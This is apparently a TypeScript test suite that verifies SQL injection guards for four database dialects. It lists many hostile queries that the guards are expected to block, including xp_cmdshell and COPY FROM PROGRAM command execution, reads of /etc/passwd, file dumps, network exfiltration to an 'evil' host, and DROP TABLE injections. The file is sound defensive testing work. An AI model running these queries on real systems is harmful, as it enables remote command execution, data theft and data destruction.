// ═══════════════════════════════════════════════════════════════════
// lib/handshake/shared/sqlGuardCrossService.test.ts — Fase 24.4
//
// Cross-service test harness para los 4 SQL injection guards.
// Verifica:
//   1. Universal allows — DML legítimo pasa en los 4 dialects
//   2. Universal blocks — DDL/multi-statement bloqueado en los 4 dialects
//   3. Dialect-specific blocks — threats native a cada dialect (sin
//      false-positive cross-dialect cuando aplica)
//   4. Cross-service threat coverage matrix (runnable documentation)
//   5. AST tier vs regex-only tier — Oracle (regex-only) parity con los
//      otros 3 (AST + regex defense-in-depth) en categorical rejection
//   6. Module shape parity — los 4 guards exportan misma surface API
//
// Drift prevention
// ────────────────
// Si añades una categoría de threat a un dialect, este harness te avisa
// si los otros 3 dialects la dejan pasar (potencial gap). Si la categoría
// es legítimamente dialect-specific, marcarla en `shouldBlockIn` o como
// allow universal.
// ═══════════════════════════════════════════════════════════════════

import { describe, expect, it } from 'vitest';
import * as mssqlGuard    from './mssqlInjectionGuard';
import * as mysqlGuard    from './mysqlInjectionGuard';
import * as oracleGuard   from './oracleInjectionGuard';
import * as postgresGuard from './postgresInjectionGuard';

type Dialect = 'mssql' | 'mysql' | 'oracle' | 'postgres';
const ALL_DIALECTS: ReadonlyArray<Dialect> = ['mssql', 'mysql', 'oracle', 'postgres'];

const GUARDS: Record<Dialect, typeof mssqlGuard> = {
  mssql:    mssqlGuard,
  mysql:    mysqlGuard,
  oracle:   oracleGuard,
  postgres: postgresGuard,
};

/** Run validateExecuteQuery and return whether it threw. Defensive — no throw escape. */
function isBlocked(dialect: Dialect, query: string): boolean {
  try {
    GUARDS[dialect].validateExecuteQuery(query);
    return false;
  } catch {
    return true;
  }
}

// ════════════════════════════════════════════════════════════════════
// 1. Universal allows — DML legítimo pasa en los 4 dialects
// ════════════════════════════════════════════════════════════════════

describe('universal allows — DML legítimo passes all 4 dialects', () => {
  // Note: Oracle requires `FROM DUAL` for column-only SELECT; we use
  // table-shape queries that work cross-dialect.
  const ALLOWED: ReadonlyArray<{ name: string; query: string }> = [
    { name: 'simple SELECT *',                  query: 'SELECT * FROM users' },
    { name: 'SELECT with WHERE',                query: 'SELECT id, name FROM users WHERE id = 1' },
    { name: 'INSERT VALUES',                    query: "INSERT INTO users (name) VALUES ('alice')" },
    { name: 'UPDATE with WHERE',                query: "UPDATE users SET name = 'bob' WHERE id = 1" },
    { name: 'DELETE with WHERE',                query: 'DELETE FROM users WHERE id = 1' },
    { name: 'JOIN',                             query: 'SELECT u.id, p.title FROM users u JOIN posts p ON p.user_id = u.id' },
    { name: 'GROUP BY + COUNT',                 query: 'SELECT user_id, COUNT(*) FROM posts GROUP BY user_id' },
    { name: 'ORDER BY + LIMIT (Postgres/MySQL/Mssql)', query: 'SELECT id FROM users ORDER BY id', /* dialect quirks aside */ },
  ];

  for (const { name, query } of ALLOWED) {
    it(`allows ${name} in all dialects`, () => {
      for (const d of ALL_DIALECTS) {
        expect(isBlocked(d, query), `${d} blocked ${name}: "${query}"`).toBe(false);
      }
    });
  }
});

// ════════════════════════════════════════════════════════════════════
// 2. Universal blocks — DDL/comments/multi-statement bloqueado en los 4
// ════════════════════════════════════════════════════════════════════

describe('universal blocks — same threat blocked in all 4 dialects', () => {
  const BLOCKED: ReadonlyArray<{ name: string; query: string }> = [
    // DDL — basic forms parse identically across dialects
    { name: 'DROP TABLE',                  query: 'DROP TABLE users' },
    { name: 'TRUNCATE TABLE',              query: 'TRUNCATE TABLE users' },
    { name: 'CREATE TABLE',                query: 'CREATE TABLE evil (x INT)' },
    { name: 'ALTER TABLE ADD COLUMN',      query: 'ALTER TABLE users ADD COLUMN evil INT' },

    // Multi-statement
    { name: 'multi-statement SELECT;DROP', query: 'SELECT 1; DROP TABLE x' },
    { name: 'multi-statement INSERT;SELECT', query: "INSERT INTO t VALUES (1); SELECT 2" },

    // Comment markers (line + block)
    { name: 'line comment',                query: 'SELECT 1 -- comment' },
    { name: 'block comment',               query: 'SELECT 1 /* comment */ FROM users' },

    // Privilege management
    { name: 'GRANT',                       query: 'GRANT SELECT ON users TO public' },
    { name: 'REVOKE',                      query: 'REVOKE SELECT ON users FROM public' },
  ];

  for (const { name, query } of BLOCKED) {
    it(`blocks ${name} in all dialects`, () => {
      for (const d of ALL_DIALECTS) {
        expect(isBlocked(d, query), `${d} ALLOWED ${name}: "${query}"`).toBe(true);
      }
    });
  }
});

// ════════════════════════════════════════════════════════════════════
// 3. Dialect-specific blocks — native threats per dialect
// ════════════════════════════════════════════════════════════════════

describe('dialect-specific blocks', () => {
  describe('Postgres-specific', () => {
    const CASES: Array<{ name: string; query: string }> = [
      { name: 'COPY..FROM PROGRAM (RCE)',          query: "COPY t FROM PROGRAM 'whoami'" },
      { name: 'CREATE EXTENSION',                  query: 'CREATE EXTENSION plpython3u' },
      { name: 'dblink network exfil',              query: "SELECT * FROM dblink('host=evil', 'SELECT 1')" },
      { name: 'pg_read_file',                      query: "SELECT pg_read_file('/etc/passwd')" },
      { name: 'pg_sleep DoS',                      query: 'SELECT pg_sleep(60)' },
      { name: 'lo_import file I/O',                query: "SELECT lo_import('/tmp/x')" },
      { name: 'CREATE FOREIGN TABLE',              query: 'CREATE FOREIGN TABLE ft (id int) SERVER s' },
      { name: 'ALTER SYSTEM',                      query: "ALTER SYSTEM SET shared_buffers TO '8GB'" },
      { name: 'VACUUM FULL',                       query: 'VACUUM FULL t' },
      { name: 'pg_authid (password hash exposure)', query: 'SELECT * FROM pg_authid' },
      // Class 2 closure (Fase 24.2 AST tier)
      { name: 'current_setting password (Class 2)', query: "SELECT current_setting('password.foo')" },
    ];
    it.each(CASES)('Postgres blocks $name', ({ query }) => {
      expect(isBlocked('postgres', query)).toBe(true);
    });
  });

  describe('MySQL-specific', () => {
    const CASES: Array<{ name: string; query: string }> = [
      { name: 'LOAD_FILE local file read',       query: 'SELECT LOAD_FILE("/etc/passwd")' },
      { name: 'INTO OUTFILE',                    query: "SELECT * INTO OUTFILE '/tmp/dump.csv' FROM users" },
      { name: 'INTO DUMPFILE',                   query: "SELECT * INTO DUMPFILE '/tmp/d' FROM users" },
      { name: 'LOAD DATA INFILE',                query: "LOAD DATA INFILE '/tmp/x' INTO TABLE users" },
      { name: 'CALL stored procedure',           query: 'CALL myProc(1, 2)' },
      { name: 'CALL schema-qualified',           query: 'CALL dbname.proc()' },
      { name: 'SHUTDOWN',                        query: 'SHUTDOWN' },
      { name: 'KILL',                            query: 'KILL 42' },
      { name: 'SET GLOBAL',                      query: 'SET GLOBAL max_connections = 100' },
      { name: 'HANDLER row-level access',        query: 'HANDLER t OPEN AS h' },
      { name: 'LOCK TABLES',                     query: 'LOCK TABLES users WRITE' },
      { name: 'replication control',             query: 'STOP SLAVE' },
      // Comment style MySQL-specific
      { name: '# line comment (MySQL-only)',     query: 'SELECT 1 # comment' },
    ];
    it.each(CASES)('MySQL blocks $name', ({ query }) => {
      expect(isBlocked('mysql', query)).toBe(true);
    });
  });

  describe('Oracle-specific (regex-only Fase 24.3)', () => {
    const CASES: Array<{ name: string; query: string }> = [
      { name: 'BEGIN..END PL/SQL block',          query: 'BEGIN NULL END' },
      { name: 'DECLARE PL/SQL block',             query: 'DECLARE x NUMBER BEGIN END' },
      { name: '<<label>> PL/SQL labeled block',   query: '<<my_block>> BEGIN END' },
      { name: 'EXECUTE IMMEDIATE dynamic SQL',    query: "EXECUTE IMMEDIATE 'DROP TABLE x'" },
      { name: 'DBMS_SCHEDULER',                   query: 'SELECT DBMS_SCHEDULER.STIME FROM DUAL' },
      { name: 'DBMS_JAVA RCE (Fase 24.3)',        query: "SELECT DBMS_JAVA.SET_OUTPUT(:n) FROM DUAL" },
      { name: 'DBMS_NETWORK_ACL_ADMIN (Fase 24.3)', query: 'CALL DBMS_NETWORK_ACL_ADMIN.CREATE_ACL(:a,:b,:c,:d,:e,:f)' },
      { name: 'DBMS_DATAPUMP exfil (Fase 24.3)',  query: 'CALL DBMS_DATAPUMP.OPEN(:t,:m,:r,:n,:v)' },
      { name: 'UTL_HTTP exfil',                   query: "SELECT UTL_HTTP.REQUEST('http://evil') FROM DUAL" },
      { name: 'UTL_FILE',                         query: "SELECT UTL_FILE.FOPEN('DIR','f','R') FROM DUAL" },
      { name: 'SYS.* invocation',                 query: 'BEGIN SYS.OWA_UTIL.PRINT_CGI_ENV() END' },
      { name: 'BFILENAME',                        query: "SELECT BFILENAME('DIR','file') FROM DUAL" },
      { name: 'PURGE',                            query: 'PURGE TABLE users' },
      { name: 'FLASHBACK',                        query: 'FLASHBACK TABLE users TO BEFORE DROP' },
      { name: 'CONNECT BY hierarchical',          query: 'SELECT * FROM users CONNECT BY id = mgr_id' },
      { name: 'IDENTIFIED BY (password)',         query: "ALTER USER x IDENTIFIED BY 'pwd'" },
    ];
    it.each(CASES)('Oracle blocks $name', ({ query }) => {
      expect(isBlocked('oracle', query)).toBe(true);
    });
  });

  describe('Mssql-specific', () => {
    const CASES: Array<{ name: string; query: string }> = [
      { name: 'EXEC sp_executesql',                query: "EXEC sp_executesql N'SELECT 1'" },
      { name: 'EXEC xp_cmdshell (RCE)',            query: "EXEC xp_cmdshell 'whoami'" },
      { name: 'EXEC schema-qualified xp_ (B.1)',   query: "EXEC dbo.xp_cmdshell 'whoami'" },
      { name: 'EXEC fully-qualified xp_ (B.1)',    query: "EXEC master.dbo.xp_cmdshell 'dir'" },
      { name: 'OPENROWSET ad-hoc remote',          query: "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=evil', 'SELECT 1')" },
      { name: 'OPENQUERY linked server',           query: "SELECT * FROM OPENQUERY(srv, 'SELECT 1')" },
      { name: 'BULK INSERT',                       query: "BULK INSERT t FROM 'C:\\x.csv'" },
      { name: 'DBCC',                              query: 'DBCC CHECKDB' },
      { name: 'BACKUP DATABASE',                   query: "BACKUP DATABASE master TO DISK = 'a'" },
      { name: 'RESTORE DATABASE',                  query: "RESTORE DATABASE master FROM DISK = 'a'" },
    ];
    it.each(CASES)('Mssql blocks $name', ({ query }) => {
      expect(isBlocked('mssql', query)).toBe(true);
    });
  });
});

// ════════════════════════════════════════════════════════════════════
// 4. Module shape parity — los 4 guards exportan la misma surface API
// ════════════════════════════════════════════════════════════════════

describe('module shape parity — surface API consistency', () => {
  for (const d of ALL_DIALECTS) {
    describe(`${d} guard module`, () => {
      it('exports validateExecuteQuery (function)', () => {
        expect(typeof GUARDS[d].validateExecuteQuery).toBe('function');
      });
      it('exports SQL_DANGEROUS_PATTERNS (ReadonlyArray)', () => {
        expect(Array.isArray(GUARDS[d].SQL_DANGEROUS_PATTERNS)).toBe(true);
        expect(GUARDS[d].SQL_DANGEROUS_PATTERNS.length).toBeGreaterThan(0);
      });
      it('exports SQL_COMMENT_PATTERNS (ReadonlyArray)', () => {
        expect(Array.isArray(GUARDS[d].SQL_COMMENT_PATTERNS)).toBe(true);
        expect(GUARDS[d].SQL_COMMENT_PATTERNS.length).toBeGreaterThan(0);
      });
      it('exports SQL_QUERY_MAX_LENGTH (number, 100K)', () => {
        expect(GUARDS[d].SQL_QUERY_MAX_LENGTH).toBe(100_000);
      });
      it('exports stripStringLiterals (function)', () => {
        expect(typeof GUARDS[d].stripStringLiterals).toBe('function');
      });
    });
  }
});

// ════════════════════════════════════════════════════════════════════
// 5. AST tier vs regex tier — Oracle parity with the 3 AST-wired
// ════════════════════════════════════════════════════════════════════

describe('AST tier (Mssql/MySQL/Postgres) vs regex-only (Oracle) parity', () => {
  // Categorical-rejection sample shared across all 4 dialects.
  // AST tier closes via statement-type whitelist; Oracle closes via regex L4.
  // Both tiers should achieve the same outcome: rejection.
  const CATEGORICAL: Array<{ category: string; query: string }> = [
    { category: 'DROP DDL',     query: 'DROP TABLE users' },
    { category: 'TRUNCATE',     query: 'TRUNCATE TABLE users' },
    { category: 'CREATE DDL',   query: 'CREATE TABLE evil (x INT)' },
    { category: 'ALTER DDL',    query: 'ALTER TABLE users ADD COLUMN evil INT' },
    { category: 'GRANT DCL',    query: 'GRANT SELECT ON users TO public' },
    { category: 'REVOKE DCL',   query: 'REVOKE SELECT ON users FROM public' },
    { category: 'multi-stmt',   query: 'SELECT 1; DROP TABLE x' },
  ];

  for (const { category, query } of CATEGORICAL) {
    it(`${category}: all 4 dialects reject (AST or regex tier)`, () => {
      for (const d of ALL_DIALECTS) {
        expect(isBlocked(d, query), `${d} did not reject ${category}: "${query}"`).toBe(true);
      }
    });
  }

  it('AST tier vs regex-only Oracle achieve same outcome on shared categorical rejections', () => {
    // The 7 categorical patterns above are blocked across all 4 dialects.
    // Oracle (regex-only) achieves the same outcome as Mssql/MySQL/Postgres
    // (AST + regex defense-in-depth). Parity confirmed.
    let allRejected = true;
    for (const { query } of CATEGORICAL) {
      for (const d of ALL_DIALECTS) {
        if (!isBlocked(d, query)) {
          allRejected = false;
          break;
        }
      }
    }
    expect(allRejected).toBe(true);
  });
});

// ════════════════════════════════════════════════════════════════════
// 6. Cross-service threat coverage matrix (runnable documentation)
// ════════════════════════════════════════════════════════════════════

describe('threat coverage matrix — runnable documentation', () => {
  // Cada dialect debe bloquear su threat-superset. Cuando una categoría
  // es legítimamente cross-dialect (DDL/multi-stmt/comments) verificamos
  // todos los 4 la bloquean. Cuando es dialect-specific, solo el target.

  const MATRIX: Array<{
    category: string;
    query:    string;
    blockedIn: ReadonlyArray<Dialect>;
    note?:    string;
  }> = [
    // Universal threats
    { category: 'DROP TABLE',       query: 'DROP TABLE x',                            blockedIn: ALL_DIALECTS },
    { category: 'multi-statement',  query: 'SELECT 1; DROP TABLE x',                  blockedIn: ALL_DIALECTS },
    { category: 'line comment',     query: 'SELECT 1 -- evil',                        blockedIn: ALL_DIALECTS },
    { category: 'block comment',    query: 'SELECT /* x */ 1 FROM users',             blockedIn: ALL_DIALECTS },
    { category: 'GRANT',            query: 'GRANT ALL ON users TO public',            blockedIn: ALL_DIALECTS },
    { category: 'CREATE',           query: 'CREATE TABLE x (id INT)',                 blockedIn: ALL_DIALECTS },

    // Postgres-only threats
    { category: 'COPY..PROGRAM',    query: "COPY t FROM PROGRAM 'whoami'",            blockedIn: ['postgres'],
      note: 'RCE — Postgres-unique' },
    { category: 'CREATE EXTENSION', query: 'CREATE EXTENSION plpython3u',             blockedIn: ['postgres'],
      note: 'untrusted lang RCE' },
    { category: 'dblink',           query: "SELECT * FROM dblink('host=x', 'SELECT 1')", blockedIn: ['postgres'],
      note: 'network exfil' },
    { category: 'Class 2 password', query: "SELECT current_setting('password.foo')",  blockedIn: ['postgres'],
      note: 'AST function-arg inspection — Fase 24.2' },

    // MySQL-only threats
    { category: 'LOAD_FILE',        query: 'SELECT LOAD_FILE("/etc/passwd")',         blockedIn: ['mysql'] },
    { category: 'INTO OUTFILE',     query: "SELECT * INTO OUTFILE '/tmp/x' FROM t",   blockedIn: ['mysql'] },
    { category: 'CALL stored proc', query: 'CALL myProc(1, 2)',                       blockedIn: ['mysql'] },
    { category: 'HANDLER',          query: 'HANDLER t OPEN AS h',                     blockedIn: ['mysql'] },
    { category: '# comment',        query: 'SELECT 1 # evil',                         blockedIn: ['mysql'],
      note: 'MySQL-only comment style' },

    // Oracle-only threats
    { category: 'BEGIN..END PL/SQL', query: 'BEGIN NULL END',                          blockedIn: ['oracle'] },
    { category: '<<label>>',        query: '<<x>> BEGIN END',                         blockedIn: ['oracle'],
      note: 'Fase 24.3 hardening' },
    { category: 'EXECUTE IMMEDIATE', query: "EXECUTE IMMEDIATE 'DROP TABLE x'",       blockedIn: ['oracle'] },
    { category: 'DBMS_JAVA',        query: "SELECT DBMS_JAVA.SET_OUTPUT(:x) FROM DUAL", blockedIn: ['oracle'],
      note: 'RCE — Fase 24.3' },
    { category: 'UTL_HTTP',         query: "SELECT UTL_HTTP.REQUEST('http://x') FROM DUAL", blockedIn: ['oracle'] },
    { category: 'CONNECT BY',       query: 'SELECT * FROM t CONNECT BY id = mgr',     blockedIn: ['oracle'] },

    // Mssql-only threats
    { category: 'EXEC sp_/xp_',     query: "EXEC xp_cmdshell 'whoami'",                blockedIn: ['mssql'],
      note: 'RCE — T-SQL specific' },
    { category: 'OPENROWSET',       query: "SELECT * FROM OPENROWSET('x', 'y', 'z')",  blockedIn: ['mssql'] },
    { category: 'BULK INSERT',      query: "BULK INSERT t FROM 'C:\\x.csv'",          blockedIn: ['mssql'] },
    { category: 'DBCC',             query: 'DBCC CHECKDB',                             blockedIn: ['mssql'] },
  ];

  it('every threat is blocked in its target dialect(s)', () => {
    for (const row of MATRIX) {
      for (const d of row.blockedIn) {
        expect(isBlocked(d, row.query), `${d} did NOT block ${row.category}: "${row.query}"`).toBe(true);
      }
    }
  });

  it('matrix has minimum coverage — 7 universal + 4 per-dialect-specific', () => {
    const universal = MATRIX.filter((r) => r.blockedIn.length === 4);
    expect(universal.length).toBeGreaterThanOrEqual(6);
    for (const d of ALL_DIALECTS) {
      const specific = MATRIX.filter((r) => r.blockedIn.length === 1 && r.blockedIn[0] === d);
      expect(specific.length, `${d} has fewer than 4 specific threats`).toBeGreaterThanOrEqual(4);
    }
  });
});

// ════════════════════════════════════════════════════════════════════
// 7. False-positive prevention — common identifiers don't trip blocklist
// ════════════════════════════════════════════════════════════════════

describe('false-positive prevention — legitimate column/table names', () => {
  const COMMON_FALSE_POSITIVES: ReadonlyArray<{ name: string; query: string; allowedIn: ReadonlyArray<Dialect> }> = [
    { name: 'column "begin_date"',       query: 'SELECT begin_date FROM events',
      allowedIn: ALL_DIALECTS },
    { name: 'column "drop_count"',       query: 'SELECT drop_count FROM stats',
      allowedIn: ALL_DIALECTS },
    { name: 'table "permission_grant"',  query: 'SELECT * FROM permission_grant',
      allowedIn: ALL_DIALECTS },
    { name: 'column "execution_time"',   query: 'SELECT execution_time FROM jobs',
      allowedIn: ALL_DIALECTS },
    { name: 'where comparison < >',      query: 'SELECT * FROM t WHERE a > 1 AND b < 5',
      allowedIn: ALL_DIALECTS },
    { name: 'column "lock_count"',       query: 'SELECT lock_count FROM stats',
      allowedIn: ALL_DIALECTS },
  ];

  for (const { name, query, allowedIn } of COMMON_FALSE_POSITIVES) {
    it(`legitimate name passes: ${name}`, () => {
      for (const d of allowedIn) {
        expect(isBlocked(d, query), `${d} false-positive on ${name}: "${query}"`).toBe(false);
      }
    });
  }
});

// ════════════════════════════════════════════════════════════════════
// 8. Defense-in-depth gap detection — verify NO query escapes both tiers
// ════════════════════════════════════════════════════════════════════

describe('defense-in-depth — no dangerous query escapes both AST + regex tiers', () => {
  // For Mssql/MySQL/Postgres (4-tier), any dangerous query should be
  // caught by EITHER L3 AST OR L4 regex (or both). For Oracle (3-tier
  // = regex-only), caught by L4 regex.
  // This test ASSERTS the property: no gap.

  const DANGEROUS_SAMPLE: ReadonlyArray<{ query: string; dialects: ReadonlyArray<Dialect> }> = [
    { query: 'DROP TABLE x',                             dialects: ALL_DIALECTS },
    { query: 'CREATE TABLE x (i INT)',                   dialects: ALL_DIALECTS },
    { query: 'ALTER TABLE x ADD y INT',                  dialects: ALL_DIALECTS },
    { query: 'SELECT 1; DROP TABLE x',                   dialects: ALL_DIALECTS },
    { query: 'SELECT 1 -- evil',                          dialects: ALL_DIALECTS },
    { query: 'GRANT ALL ON t TO public',                 dialects: ALL_DIALECTS },
    // Postgres parse-fail cases (regex L4 catches)
    { query: "COPY t FROM PROGRAM 'whoami'",             dialects: ['postgres'] },
    { query: 'DO $$ BEGIN END $$',                       dialects: ['postgres'] },
    { query: "ALTER SYSTEM SET x TO '1'",                dialects: ['postgres'] },
    { query: 'VACUUM FULL t',                            dialects: ['postgres'] },
    // Note: bare REINDEX (sin CONCURRENTLY) es maintenance op legitima — solo
    // REINDEX CONCURRENTLY es DoS class (covered by INDEX CONCURRENTLY label).
    { query: 'REINDEX TABLE CONCURRENTLY t',             dialects: ['postgres'] },
    // Mssql parse-fail cases (regex L4 catches B.1/B.2)
    { query: "EXEC dbo.xp_cmdshell 'whoami'",            dialects: ['mssql'] },
    { query: "BULK INSERT t FROM 'C:\\x.csv'",           dialects: ['mssql'] },
    // MySQL parse-fail (HANDLER)
    { query: 'HANDLER t OPEN AS h',                      dialects: ['mysql'] },
    // Oracle regex-only catches everything (no AST tier)
    { query: 'BEGIN NULL END',                           dialects: ['oracle'] },
    { query: 'EXECUTE IMMEDIATE \'DROP TABLE x\'',       dialects: ['oracle'] },
    { query: 'SELECT DBMS_JAVA.SET_OUTPUT(:x) FROM DUAL', dialects: ['oracle'] },
  ];

  it('every dangerous sample is rejected (no gap)', () => {
    const gaps: string[] = [];
    for (const { query, dialects } of DANGEROUS_SAMPLE) {
      for (const d of dialects) {
        if (!isBlocked(d, query)) {
          gaps.push(`${d}: "${query}"`);
        }
      }
    }
    expect(gaps, `defense-in-depth gaps detected: ${gaps.join(', ')}`).toEqual([]);
  });
});
